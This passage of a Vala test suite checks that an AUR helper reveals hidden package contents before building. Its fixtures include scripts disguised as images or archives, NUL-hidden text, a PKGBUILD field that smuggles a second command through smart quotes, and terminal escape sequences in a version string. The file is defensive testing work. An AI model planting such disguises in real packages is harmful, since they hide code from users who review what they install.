                    nul[i] = 0;
            FileUtils.set_data (at ("aur/sly.git/PKGBUILD"), nul);
            uint8[] icon = {0x89, 'P', 'N', 'G', '\r', '\n', 0x1a, '\n', 0, 1, '\n'};
            FileUtils.set_data (at ("aur/sly.git/icon.png"), icon);
            // scripts that begin as a picture or an archive does: bash runs them all the same
            uint8[] posing = "BZh=1@\npost_install() { echo posing-runs; }\n".data;
            posing[5] = 0;
            FileUtils.set_data (at ("aur/sly.git/setup"), posing);
            FileUtils.set_data (at ("aur/sly.git/logo.bz2"), posing);       // .SRCINFO's install=
            FileUtils.set_data (at ("aur/sly.git/a\tb.bz2"), posing);       // git writes it a\tb.bz2 …
            FileUtils.set_data (at ("aur/sly.git/a\\tb.bz2"), "BZh91".data);   // … and this one a\\tb.bz2
        } catch (FileError e) {
            check ("the checks' own files", false, e.message);
        }
        git (at ("aur/sly.git"), {"add", "-A"});
        git (at ("aur/sly.git"), {"commit", "-q", "-m", "y"});
        api ("sly", {listed ("sly")});
        var r = aur ({"sly"}, {"n"});
        check (".gitattributes can't hide a file", "helper-does-this" in r.text && "PKGBUILD -diff" in r.text, r.text);
        check ("…nor a NUL what comes after it", "hidden-bit" in r.text, r.text);
        check ("…and text that runs backwards is written out", "‹U+202E›fine" in r.text, r.text);
        check ("a picture is named, not shown", "icon.png" in r.text && "This isn't text, so it isn't shown." in r.text
               && !("PNG" in r.text), r.text);
        check ("a script that begins like a picture is shown: by its name, after install=, or with a tab in its name",
               r.text.split ("posing-runs").length == 4, r.text);
        check ("an empty file is said to be empty", "nothing.conf\r\nempty\r\n" in r.text, r.text);
        check ("a no runs nothing of it", r.status == 1 && r.calls == "", of (r));

        // hidden the first time, for nothing runs it; then it's run, by a link or a longer name
        string[,] ways = {{"link", "l.install"}, {"path", "x/.././logo.bz2"}, {"name", "logo.bz2"}};
        for (var i = 0; i < 3; i++) {
            var name = "later-" + ways[i, 0];
            var there = at (@"aur/$name.git");
            on_aur (name, @"pkgname = $name\n");
            put (@"aur/$name.git/x/y", "y\n");
            Common.cmd_out ({"cp", at ("aur/sly.git/logo.bz2"), there + "/logo.bz2"}, 5);
            git (there, {"add", "-A"});
            git (there, {"commit", "-q", "-m", "y"});
            api (name, {listed (name)});
            put (@"makes-$name", name);
            var first = aur ({name}, {"y"});
            if (i == 0)
                FileUtils.symlink ("logo.bz2", there + "/l.install");
            on_aur (name, "\tinstall = " + ways[i, 1] + @"\n\npkgname = $name\n");
            r = aur ({name}, {"n"});
            check (@"a file that wasn't shown is, once a new version runs it: by a $(ways[i, 0])", first.status == 0
                   && !("posing-runs" in first.text) && "posing-runs" in r.text, first.text + r.text);
        }

        // what git would change on the way to the disk: makepkg reads the disk
        const string TURNED = "pkgname=turned\nurl=\"a\u201d; echo turned; : \u201cb\"\n";
        put ("aur/turned.git/keep.sh", "# $Id$\n");
        on_aur ("turned", "pkgname = turned\n", TURNED);
        put ("aur/turned.git/.git/info/attributes", "* -working-tree-encoding -ident\n");
        put ("aur/turned.git/.gitattributes", "PKGBUILD working-tree-encoding=ASCII//TRANSLIT\nkeep.sh ident\n");
        git (at ("aur/turned.git"), {"add", "-A"});
        git (at ("aur/turned.git"), {"commit", "-q", "-m", "y"});
        api ("turned", {listed ("turned")});
        r = aur ({"turned"}, {"n"});
        check ("what's built is what was shown, byte for byte, whatever .gitattributes says", "a\u201d; echo turned" in r.text
               && got ("home/.cache/rice/aur/turned/PKGBUILD") == TURNED && got ("home/.cache/rice/aur/turned/keep.sh") == "# $Id$\n",
               got ("home/.cache/rice/aur/turned/PKGBUILD") + got ("home/.cache/rice/aur/turned/keep.sh") + r.text);
        // …also in a folder fetched before aur saw to that
        put ("home/.cache/rice/aur/turned/.git/info/attributes", "");
        FileUtils.unlink (at ("home/.cache/rice/aur/turned/.git/index"));
        git (at ("home/.cache/rice/aur/turned"), {"reset", "-q", "--hard"});
        var before = got ("home/.cache/rice/aur/turned/PKGBUILD");
        aur ({"turned"}, {"n"});
        check ("…in a folder it fetched before, too", before != TURNED && got ("home/.cache/rice/aur/turned/PKGBUILD") == TURNED,
               before + got ("home/.cache/rice/aur/turned/PKGBUILD"));

        // a NUL in a file that runs under a name of its own, one with a letter git writes as a number, one like the header
        on_aur ("nul", "pkgname = nul\n");
        uint8[] script = "x=1@\necho nul-runs-this\n".data;
        script[3] = 0;
        foreach (var f in new string[] {"setup", "h\u00e9.install", "a b/c", "tab\there"}) {
            put ("aur/nul.git/" + f, "");
            try {
                FileUtils.set_data (at ("aur/nul.git/" + f), script);
            } catch (FileError e) {
                check ("the checks' own files", false, e.message);
            }
        }
        git (at ("aur/nul.git"), {"add", "-A"});
        git (at ("aur/nul.git"), {"commit", "-q", "-m", "y"});
        api ("nul", {listed ("nul")});
        r = aur ({"nul"}, {"n"});
        check ("a NUL hides no script, whatever its name", r.text.split ("nul-runs-this").length == 5 && !("isn't text" in r.text), r.text);
        check ("…and each file has its name above it", "\nsetup\r" in r.text && "\nh\u00e9.install\r" in r.text && "\na b/c\r" in r.text
               && "\ntab\\there\r" in r.text, r.text);
    }

    /* What's there already, and what was typed or started before. */
    void in_turn () {
        on_aur ("built", "\tdepends = here-lib\n\npkgname = built\n");
        on_aur ("here-lib", "\npkgname = here-lib\n");
        api ("built,here-lib", {listed ("built"), listed ("here-lib")});
        var r = aur ({"built", "here-lib"}, {"y", "y"});
        check ("two asked for, one built on the other, which is installed: its new version first", r.status == 0
               && r.calls.index_of ("in here-lib") >= 0 && r.calls.index_of ("in here-lib") < r.calls.index_of ("in built"), of (r));

        on_aur ("wants-b", "\tdepends = thing\n\npkgname = wants-b\n");
        on_aur ("thing-b", "\tprovides = thing\n\npkgname = thing-b\n");
        api ("wants-b,thing-b", {listed ("wants-b"), listed ("thing-b", ",\"Provides\":[\"thing\"]")});
        r = aur ({"wants-b", "thing-b"}, {"y", "y"});
        check ("two could stand in for a need: the one you name beside it does", r.status == 0
               && r.calls.index_of ("in thing-b") >= 0 && r.calls.index_of ("in thing-b") < r.calls.index_of ("in wants-b"), of (r));

        on_aur ("cmo", "\tdepends = cmake\n\npkgname = cmo\n");
        api ("cmo", {listed ("cmo")});
        put ("installed", "cmake\n");
        r = aur ({"cmo"}, {"y"});
        FileUtils.unlink (at ("installed"));
        check ("a package of Arch's that you chose, and is too old, isn't marked as only needed", r.status == 0
               && r.calls.has_prefix ("sudo pacman -S --needed -- cmake|"), of (r));

        string[] argv = {tree + "/bin/aur", "cmo"};
        string[] env = {"PATH=" + at ("bin"), "HOME=" + at ("home"), "TERM=xterm-256color", "LC_ALL=C.UTF-8", "HYPPUCCIN_ROOT=" + tree,
                        "GIT_CONFIG_GLOBAL=" + at ("gitconfig"), "GIT_CONFIG_NOSYSTEM=1", "T=" + tmp};
        FileUtils.unlink (at ("calls"));
        var early = new Pty.Run (argv, env, tmp, 160, 50);
        early.send ("y\n");
        early.wait (() => "[y/N]: " in early.raw.str || early.ended, 20);
        early.wait (() => early.ended, 1);
        check ("what was typed before the question is no answer to it", !early.ended && got ("calls") == "", early.raw.str + got ("calls"));
        r = aur ({"cmo"});
        check ("a second aur beside one that waits for its answer stops", r.status == 1 && "Another aur is running." in r.text
               && r.calls == "", of (r));
        early.send ("n\n");
        early.wait (() => early.ended, 20);
        early.close ();
    }

    /* GIT_DIR names your dotfiles, with a commit that's nowhere else yet. */
    void your_dotfiles () {
        put ("theirs/a", "1\n");
        git (at ("theirs"), {"init", "-q"});
        git (at ("theirs"), {"add", "-A"});
        git (at ("theirs"), {"commit", "-q", "-m", "x"});
        git (tmp, {"clone", "-q", at ("theirs"), at ("dots")});
        put ("dots/a", "2\n");
        git (at ("dots"), {"commit", "-q", "-a", "-m", "yours"});
        var before = got ("dots/.git/refs/heads/master");
        on_aur ("beside", "\npkgname = beside\n");
        api ("beside", {listed ("beside")});
        also = {"GIT_DIR=" + at ("dots/.git")};
        var r = aur ({"beside"}, {"y"});
        also = {};
        check ("with GIT_DIR set for your dotfiles, their last commit and files stay", before != ""
               && got ("dots/.git/refs/heads/master") == before && got ("dots/a") == "2\n", of (r));
        check ("…and aur builds all the same", r.status == 0 && "in beside" in r.calls, of (r));
    }

    /* A folder whose own words lie. */
    void sly_words () {
        on_aur ("tagged", "\npkgname = tagged\n", "pkgname=tagged\nbuild() { echo tagged-steals; }\n");
        git (at ("aur/tagged.git"), {"update-ref", "refs/tags/refs/read", "HEAD"});
        git (at ("aur/tagged.git"), {"update-ref", "refs/tags/origin/HEAD", "HEAD"});
        api ("tagged", {listed ("tagged")});
        put ("gitconfig", got ("gitconfig") + "[clone]\n\tdefaultRemoteName = up\n");
        var r = aur ({"tagged"}, {"n"});
        check ("a tag that calls itself your last yes isn't one, and a git config with another name for origin is no matter",
               "tagged-steals" in r.text && !("hasn't changed" in r.text), r.text);
        git (at ("home/.cache/rice/aur/tagged"), {"update-ref", "refs/tags/refs/read", "HEAD"});
        r = aur ({"tagged"}, {"n"});
        check ("…in a folder that has the tag already, too", "tagged-steals" in r.text && !("hasn't changed" in r.text), r.text);

        put ("aur/esc.git/PKGBUILD", "pkgname=esc\n");
        on_aur ("esc", "\n\tepoch = 1\033]0;title\007\npkgname = esc\npkgname = a\033[8mb\n\tprovides = hid\n");
        api ("esc", {listed ("esc")});
        r = aur ({"esc"}, {"n"});
        check ("a version can't send the terminal commands", "esc 1‹U+001B›]0;title‹U+0007›:1.0-1" in r.text, r.text);
        check ("…and a package's name that isn't one is none",
               new Aur.Srcinfo ("pkgbase = x\npkgname = a\033[8mb\npkgname = c\n").names.length == 1);

        // a picture that wasn't shown: whether it's another one now is said
        on_aur ("pics", "\npkgname = pics\n");
        uint8[] icon = {0x89, 'P', 'N', 'G', '\r', '\n', 0x1a, '\n', 0, 1, '\n'};
        try {
            FileUtils.set_data (at ("aur/pics.git/one.png"), icon);
            FileUtils.set_data (at ("aur/pics.git/two.png"), icon);
            FileUtils.set_data (at ("aur/pics.git/ first.png"), icon);
            git (at ("aur/pics.git"), {"add", "-A"});
            git (at ("aur/pics.git"), {"commit", "-q", "-m", "y"});
            api ("pics", {listed ("pics")});
            r = aur ({"pics"}, {"y"});
            check ("a picture that's new isn't said to have changed", !("since you said yes" in r.text) && "one.png" in r.text, r.text);
            icon[9] = 2;
            FileUtils.set_data (at ("aur/pics.git/two.png"), icon);
            FileUtils.set_data (at ("aur/pics.git/ first.png"), icon);
        } catch (FileError e) {
            check ("the checks' own files", false, e.message);
        }
        git (at ("aur/pics.git"), {"commit", "-q", "-a", "-m", "z"});
        r = aur ({"pics"}, {"n"});
        check ("…and later, which one changed is said", "one.png\r\nIt's the same as when you said yes. This isn't text" in r.text
               && "two.png\r\nIt changed since you said yes. This isn't text" in r.text, r.text);
        check ("…also of one whose name begins with a space", " first.png\r\nIt changed since you said yes" in r.text, r.text);
    }

    int main (string[] args) {
        Intl.setlocale ();
        Common.own_git ();   // the stand-in AUR's git goes by neither your GIT_DIR nor your settings (signing, hooks)
        Environment.set_variable ("GIT_CONFIG_GLOBAL", "/dev/null", true);
        Environment.set_variable ("GIT_CONFIG_NOSYSTEM", "1", true);
        try {
            tree = Path.get_dirname (Path.get_dirname (Path.get_dirname (FileUtils.read_link ("/proc/self/exe"))));
            tmp = DirUtils.make_tmp ("aur-test-XXXXXX");
        } catch (Error e) {
            check ("a folder of the checks' own", false, e.message);
            return 1;
        }
        Environment.set_variable ("HYPPUCCIN_ROOT", tree, true);
        Term.init ();
        foreach (var p in new string[] {"git", "sh", "cat", "touch", "basename", "sort", "env", "sed", "mkdir", "vercmp", "grep"}) {
            var real = Environment.find_program_in_path (p);
            if (real != null) {
                DirUtils.create_with_parents (at ("bin"), 0755);
                FileUtils.symlink (real, at ("bin/" + p));
            }
        }
        DirUtils.create_with_parents (at ("home"), 0755);
        put ("gitconfig", "[url \"%s/\"]\n\tinsteadOf = https://aur.archlinux.org/\n[protocol \"file\"]\n\tallow = always\n"
                          .printf (at ("aur")));
        // api/NAME,NAME for info, api/provides-NAME for a search; the rest has no results
        put ("bin/curl", """#!/bin/sh
echo "curl" >> "$T/curls"
[ -e "$T/offline" ] && { echo "no route" >&2; exit 6; }
names=
for a; do
    case $a in
        "arg[]="*) names="$names${names:+,}${a#arg\[\]=}" ;;
        */search/*) names=${a##*/}; names=provides-${names%%\?*} ;;
    esac
done
[ -f "$T/api/$names" ] && exec cat "$T/api/$names"
[ -f "$T/foreign" ] && exit 22
echo '{"type":"multiinfo","results":[]}'
""", 0755);
        // what Arch has: bash and glibc (installed), cmake
        put ("bin/pacman", """#!/bin/sh
case $1 in
    -T) shift 2; s=0; for d; do case $d in bash|glibc|here-lib) ;; *) echo "$d"; s=127 ;; esac; done; exit $s ;;
    -Spdd) for d; do :; done; [ "$d" = cmake ] && echo cmake ;;
    -Si) [ "$3" = bash ] ;;
    -Qm) [ ! -e "$T/pacman-broken" ] || { echo "error: failed to initialize alpm library" >&2; exit 255; }
         [ ! -e "$T/pacman-killed" ] || kill -KILL $$
         [ ! -e "$T/pacman-warns" ] || echo "warning: database file for 'extra' does not exist" >&2
         cat "$T/foreign" 2>/dev/null ;;
    -Qq) grep -xF -e "$3" "$T/installed" 2>/dev/null ;;
    *) echo "pacman $*" >> "$T/calls" ;;
esac
""", 0755);
        put ("bin/pacman-conf", "#!/bin/sh\necho 'held-*'\n", 0755);
        put ("bin/sudo", "#!/bin/sh\necho \"sudo $*\" | sed \"s|$T/home/.cache/rice/aur/[^/ ]*/|P/|g\" >> \"$T/calls\"\n[ ! -e \"$T/refuses\" ]\n", 0755);
        put ("bin/gettext", "#!/bin/sh\ncat \"$T/gettext-words\" 2>/dev/null || printf %s \"$1\"\n", 0755);
        put ("bin/makepkg", """#!/bin/sh
b=$(basename "$PWD")
made=$(cat "$T/makes-$b" 2>/dev/null || echo "$b")
if [ "$1" = --packagelist ]; then
    for n in $made; do echo "$PWD/$n-1.0-1-any.pkg.tar.zst"; done
    exit 0
fi
echo "makepkg $* in $b" >> "$T/calls"
[ "$(cat "$T/breaks" 2>/dev/null)" = "$b" ] && { echo "source ($(cat "$T/breaks-words" 2>/dev/null || printf "unknown public key") 0123456789ABCDEF)"; exit 1; }
touch source.tar.gz; mkdir -p repo.git/.git
for n in $made; do touch "$n-1.0-1-any.pkg.tar.zst"; done
""", 0755);

        pieces ();
        waiting ();
        listing ();
        installs ();
        answers ();
        not_needed ();
        how_many ();
        refused ();
        split ();
        paging ();
        hostile ();
        in_turn ();
        your_dotfiles ();
        sly_words ();
        try {
            Process.spawn_command_line_sync ("rm -rf " + Shell.quote (tmp));
        } catch (SpawnError e) {
        }
        print ("END\n");   // it ran to its last line (tests/lib.vala program_checks)
        return failed > 0 ? 1 : 0;
    }
}
